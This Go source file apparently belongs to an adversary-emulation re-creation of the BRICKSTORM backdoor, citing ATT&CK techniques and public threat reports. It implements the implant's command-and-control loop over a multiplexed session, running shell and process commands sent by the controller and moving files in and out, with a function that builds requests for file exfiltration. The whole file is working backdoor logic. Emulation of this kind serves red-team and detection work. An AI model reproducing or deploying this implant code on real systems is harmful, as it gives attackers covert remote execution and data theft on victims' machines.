package wssotp

import (
	"encoding/json"
	"fmt"
	"brickstorm/logger"
	"brickstorm/wssotp/comms"
	"brickstorm/wssotp/pkg/webserver"
	"brickstorm/wssotp/task_util"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"syscall"
	"time"

	"github.com/hashicorp/yamux"
)

const (
	WEB_SERVER_LISTEN_ADDRESS = "192.168.122.66:9999"
)

/*
InitCommandLoop

	About:
		Launches, processes, and delegates commands from the C2 to the handlers.
	MITRE ATT&CK Techniques:
		T1071.001: Application Layer Protocol: Web Protocols
		T1572: Protocol Tunneling
		T1573.002: Encrypted Channel: Asymmetric Cryptography
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a#Figure3
		https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
*/
func InitCommandLoop(session *yamux.Session) {
	defer session.Close()

	// initalize the handlers if applicable
	logger.Info("Initializing handlers")
	HandleServer()
	logger.Info("Handler initialization completed.")

	// loop for tasking while connection is active
	logger.Info("Starting C2 comms loop")
	for {
		stream, err := session.Accept()
		if err != nil {
			logger.Error(fmt.Sprintf("Failed to accept stream, waiting to reattempt in %s: %s", comms.REATTEMPT_COMMS_WAIT, err.Error()))
			time.Sleep(comms.REATTEMPT_COMMS_WAIT)
			session.Close()
			session = comms.ConnectSocket()
			continue
		}

		// pass off stream to goroutine to not block
		go handleStream(stream)
	}
}

/*
handleStream

	About:
		Processes message/task from the C2 and writes the output back before closing the stream.
		Will write error to stream and log before closing it if any occur.
*/
func handleStream(stream net.Conn) {
	defer stream.Close()

	decoder := json.NewDecoder(stream)
	encoder := json.NewEncoder(stream)

	var resp comms.ServerMessage
	if err := decoder.Decode(&resp); err != nil {
		logger.Error(fmt.Sprintf("Failed to read server message, dropping stream: %s", err.Error()))
		return
	}

	switch resp.Handler {
	case comms.HEARTBEAT_CODE:
		logger.Info("Recieved heartbeat request from C2")
		if err := encoder.Encode(comms.CreateHeartbeatResponse()); err != nil {
			logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
		}
	case comms.WEB_SERVER_CODE:
		logger.Info(fmt.Sprintf("Received web server task from server: {Endpoint: %s}", resp.Endpoint))

		// we want to handle this differently to keep the stream open while we receive the file bytes
		if resp.Endpoint == comms.DOWNLOAD_TASK {
			handleDownloadStream(encoder, decoder, &resp)
			return
		} else if resp.Endpoint == comms.UPLOAD_TASK {
			handleUploadStream(encoder, decoder, &resp)
			return
		}
		output := task_util.ForwardWebServerRequest(WEB_SERVER_LISTEN_ADDRESS, resp.Endpoint, resp.Data, resp.FilePath, resp.Append)
		if err := encoder.Encode(output); err != nil {
			logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
		}
	case comms.SHELL_EXEC_CODE, comms.PROCESS_EXEC_CODE:
		logger.Info(fmt.Sprintf("Received exec task from server: %s", string(resp.Data)))
		output := task_util.ForwardCmdExec(string(resp.Data), resp.Handler)
		if err := encoder.Encode(output); err != nil {
			logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
		}
	}
	return
}

/*
handleDownloadStream

	About:
		Processes a file download web server request from the C2. Keeps the stream open while the C2 sends
		file chunks. Will log error and close stream if any occur.
*/
func handleDownloadStream(encoder *json.Encoder, decoder *json.Decoder, resp *comms.ServerMessage) {
	// send the first put-file request
	output := task_util.ForwardWebServerRequest(WEB_SERVER_LISTEN_ADDRESS, resp.Endpoint, resp.Data, resp.FilePath, resp.Append)
	if err := encoder.Encode(output); err != nil {
		logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
		return
	}
	totalPut, _ := strconv.Atoi(output.Data)

	// loop for file chunks until stream is closed
	for {
		var resp comms.ServerMessage
		if err := decoder.Decode(&resp); err != nil {
			if err != io.EOF {
				logger.Error(fmt.Sprintf("Failed to read server message, dropping stream: %s", err.Error()))
			}
			return
		}

		output := task_util.ForwardWebServerRequest(WEB_SERVER_LISTEN_ADDRESS, resp.Endpoint, resp.Data, resp.FilePath, resp.Append)
		if bytesPut, err := strconv.Atoi(output.Data); err == nil {
			totalPut += bytesPut
			output.Data = strconv.Itoa(totalPut)
		}
		if err := encoder.Encode(output); err != nil {
			logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
			return
		}
	}
}

/*
handleUploadStream

	About:
		Processes a file upload web server request from the C2. Keeps the stream open while sending
		file chunks. Will log error and close stream if any occur.
*/
func handleUploadStream(encoder *json.Encoder, decoder *json.Decoder, resp *comms.ServerMessage) {
	// send the first get-file request
	output := task_util.ForwardWebServerRequest(WEB_SERVER_LISTEN_ADDRESS, resp.Endpoint, task_util.CreateExfilPostBodyJSON(resp.FilePath, resp.Offset), "", "")
	if err := encoder.Encode(output); err != nil {
		logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
		return
	}

	// loop for file requests until stream is closed
	for {
		var resp comms.ServerMessage
		if err := decoder.Decode(&resp); err != nil {
			if err != io.EOF {
				logger.Error(fmt.Sprintf("Failed to read server message, dropping stream: %s", err.Error()))
			}
			return
		}

		output := task_util.ForwardWebServerRequest(WEB_SERVER_LISTEN_ADDRESS, resp.Endpoint, task_util.CreateExfilPostBodyJSON(resp.FilePath, resp.Offset), "", "")
		if err := encoder.Encode(output); err != nil {
			logger.Error(fmt.Sprintf("Failed to write message to server: %s", err.Error()))
			return
		}
	}
}

/*
HandleServer

	About:
		Starts the web server and waits for interrupt to trigger graceful shutdown.
*/
func HandleServer() {
	// Start web server
	logger.Info("Launching web server")
	webserver.Start(WEB_SERVER_LISTEN_ADDRESS)
	logger.Success("Web server is listening on: ", WEB_SERVER_LISTEN_ADDRESS)

	// Wait for shutdown signal in go routine
	go func() {
		signalChannel := make(chan os.Signal, 1)
		signal.Notify(signalChannel, os.Interrupt, syscall.SIGTERM)
		s := <-signalChannel
		logger.Info(fmt.Sprintf("Received signal %s: stopping web server and terminating process.", s))
		webserver.Stop()
		os.Exit(0)
	}()
}
